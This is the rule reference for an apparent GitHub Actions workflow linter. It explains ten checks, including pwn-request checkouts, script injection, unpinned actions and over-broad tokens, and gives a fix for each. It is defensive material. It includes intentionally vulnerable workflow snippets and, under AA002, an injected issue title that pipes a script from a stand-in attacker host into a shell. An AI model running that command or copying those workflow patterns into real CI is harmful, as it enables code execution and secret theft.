# Rules

Every rule has a stable ID, used in all outputs and in suppression comments. Severity can vary inside a rule: an injection in a workflow that runs on `issues` is worse than the same injection on `push`.

To accept a finding on purpose, put a comment on the reported line or on a comment-only line just above it:

```yaml
# actions-audit: ignore[AA009] the artifact is only shown as text
- uses: actions/download-artifact@...
```

`# actions-audit: ignore` without a list accepts every rule on that line. Write the reason after it; the next person will want to know.

Two triggers matter in many rules. **Privileged triggers** (`pull_request_target`, `workflow_run`, `issue_comment`, `issues`, `discussion`, `discussion_comment`) run in the context of the base repository, with its secrets and, unless restricted, a token that can write, on events that anyone with a GitHub account can cause. **Pull request triggers** (`pull_request` and the review events) from a fork get a read-only token and no secrets, but still run the fork's code on the runner.

---

## AA001 untrusted-checkout

**Untrusted pull request code checked out in a privileged workflow.** Critical.

A `pull_request_target`, `workflow_run` or `issue_comment` workflow checks out the head of a pull request: `actions/checkout` with `ref` pointing at `github.event.pull_request.head.sha`, `github.head_ref`, `refs/pull/...`, the fork repository, or a script running `gh pr checkout` or `git fetch` of a pull request.

The workflow has secrets and a write token; the checked-out code belongs to the attacker. If anything afterwards runs it (`npm install` runs install scripts, `make` runs the Makefile, linters and test runners read config files from the repository), the attacker runs code with those privileges. This is the "pwn request" described by GitHub Security Lab.

```yaml
on: pull_request_target
jobs:
  test:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # AA001
      - run: npm ci && npm test
```

**Fix.** Use `pull_request` for anything that runs the pull request's code. If a privileged step is really needed (commenting, labelling), split the work: a `pull_request` workflow builds and uploads results as an artifact, a separate privileged workflow only reads them (and see AA009).

**Limits.** The rule cannot tell whether a later step actually executes the code. A workflow that only reads the diff is still reported: check it, then accept it with a comment.

## AA002 script-injection

**Attacker-controlled text expanded inside a script.** High on privileged triggers, medium otherwise, low for `inputs`.

`${{ }}` expressions are replaced in the text of a `run:` script (or an `actions/github-script` script) before the shell or Node.js starts. A field that anyone can write, such as an issue title, a pull request body, a comment or a branch name, becomes code:

```yaml
on: issues
jobs:
  greet:
    steps:
      - run: echo "New issue: ${{ github.event.issue.title }}"   # AA002
```

An issue titled `"; curl https://evil.example/x | sh; "` runs the attacker's command. A branch name works too: in December 2024 the Ultralytics project had malicious releases published from its own CI after a branch name was expanded in a `pull_request_target` workflow.

The rule knows the fields listed as untrusted by GitHub's documentation and GitHub Security Lab (titles and bodies of issues, pull requests, discussions and comments; branch names; commit messages and author names and emails; `toJSON(github.event)`), and follows them through `env:` when a script uses `${{ env.NAME }}`. Inputs of `workflow_dispatch` and `workflow_call` are reported as low: whoever runs the workflow already has write access, but the fix is the same.

**Fix.** Pass the value through an environment variable. The shell then reads it as data when the script runs:

```yaml
      - env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "New issue: $TITLE"
```

In `actions/github-script`, read the field from `context.payload` instead of pasting it into the code.

## AA003 unpinned-action

**Action not pinned to a commit SHA.** Medium for third-party actions, reusable workflows and container images; low for actions published by GitHub (`actions/*`, `github/*`).

A tag such as `@v2` is a pointer that the action's maintainers can move, and so can anyone who steals their credentials. In March 2025 the tags of `tj-actions/changed-files` were moved to a malicious commit that printed CI secrets into build logs (CVE-2025-30066); every workflow using a tag ran it. A full 40-character commit SHA cannot be moved.

```yaml
- uses: some-org/labeler@v2                                    # AA003, medium
- uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8  # v5.0.0  (fine)
- uses: docker://ghcr.io/some-org/tool:latest                  # AA003, pin @sha256:...
```

Actions and reusable workflows from the repository's own owner are not reported: the owner is read from the `origin` remote in `.git/config`, or is the account given to `--github`. Add other owners you trust with `--trust-owner`. Each action is reported once per file, with the other lines where it is used listed in the message.

**Fix.** Pin the SHA and keep the version in a comment, then let Dependabot (`package-ecosystem: github-actions`) open pull requests when new versions come out. It updates the SHA and the comment together.

## AA004 token-permissions

**GITHUB_TOKEN permissions too broad or not declared.** High for `write-all`; medium when nothing is declared on a privileged trigger, low otherwise.

Without a `permissions:` key, the token gets the repository default, which on many older repositories and organizations is read and write on almost everything. Any step that is compromised (AA002, AA003) then holds that token.

**Fix.** Declare the minimum at the top of the workflow and widen it only in the job that needs more:

```yaml
permissions:
  contents: read
jobs:
  release:
    permissions:
      contents: write
```

## AA005 self-hosted-runner

**Self-hosted runner reachable from pull requests.** High.

A job runs on `self-hosted` and the workflow runs on pull request events. On a public repository, a fork's pull request can then run code on that machine, and the machine usually keeps state between jobs. GitHub's documentation advises never using self-hosted runners with public repositories.

**Fix.** Use GitHub-hosted runners for anything triggered by pull requests, or keep self-hosted runners for private repositories and trusted events (`push` to protected branches). The rule cannot know whether the repository is public; on a private one, accept it with a comment.

## AA006 secrets-inherit

**All secrets passed to a workflow in another repository.** Medium.

`secrets: inherit` gives a reusable workflow every secret the caller has access to. If that workflow lives in someone else's repository and is not pinned, its owner can change what it does with them.

**Fix.** Pass secrets by name (`secrets: { NPM_TOKEN: ${{ secrets.NPM_TOKEN }} }`) and pin the workflow to a SHA. Workflows in the same repository (`./.github/workflows/...`) or from the same owner are not reported.

## AA007 credentials-in-artifact

**Git credentials can end up in an uploaded artifact.** High.

`actions/checkout` stores the token in `.git/config` unless `persist-credentials: false`. If the job then uploads the whole workspace (`path: .`) with a version of `upload-artifact` that includes hidden files (v3 and earlier, or v4+ with `include-hidden-files: true`), anyone who can download the artifact (on a public repository, anyone) gets the token. This pattern was published as "ArtiPACKED" in 2024; since v4.4 `upload-artifact` leaves hidden files out by default.

**Fix.** `persist-credentials: false` on every checkout that does not need to push, and upload only the folder you need (`path: dist/`).

## AA008 unsecure-commands

**Deprecated unsafe workflow commands re-enabled.** High.

`ACTIONS_ALLOW_UNSECURE_COMMANDS: true` brings back `set-env` and `add-path`, which GitHub disabled in 2020 because any text a step prints (a test name, a log line from a dependency) could set environment variables like `NODE_OPTIONS` or `LD_PRELOAD` for the following steps.

**Fix.** Remove it and write to the files in `$GITHUB_ENV` and `$GITHUB_PATH`.

## AA009 untrusted-artifact

**Artifact from a possibly untrusted run used in a privileged workflow.** Medium.

A `workflow_run` workflow downloads artifacts from the run that triggered it (`actions/download-artifact` with `run-id`, `dawidd6/action-download-artifact`, `gh run download`). If that run came from a fork's pull request, the artifact is whatever the attacker put in it. Unzipping it over files in the workspace, executing it, or writing its content to `$GITHUB_ENV` or `$GITHUB_OUTPUT` hands the attacker the privileged workflow.

Downloads without `run-id` are not reported: they fetch artifacts of the same run.

**Fix.** Download into a dedicated folder, treat every file as data (validate a number before using it as one), never execute or `source` it. Accept the finding with a comment once you have checked this.

## AA010 privileged-trigger

**Trigger that runs with secrets on events from outsiders.** Info, hidden by default (`--min-severity info` shows it).

A reminder that `pull_request_target` and `workflow_run` deserve a careful read, even when no other rule fires.
